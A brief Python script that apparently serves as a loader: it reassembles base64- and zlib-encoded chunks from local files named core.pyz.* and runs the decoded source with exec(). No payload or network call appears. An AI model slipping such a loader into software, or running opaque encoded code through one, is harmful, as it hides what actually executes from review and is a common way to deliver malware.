import base64
import glob
import os
import re
import zlib


def _read(path):
    with open(path, "r", encoding="ascii") as f:
        return "".join(f.read().split())


def _key(path):
    m = re.search(r"(\d+)$", path)
    return int(m.group(1)) if m else -1


payload = ""
for path in sorted(glob.glob("core.pyz.*"), key=_key):
    payload += _read(path)

if not payload and os.path.exists("core.pyz"):
    payload = _read("core.pyz")

source = zlib.decompress(base64.b64decode(payload))
exec(compile(source, "core.py", "exec"))
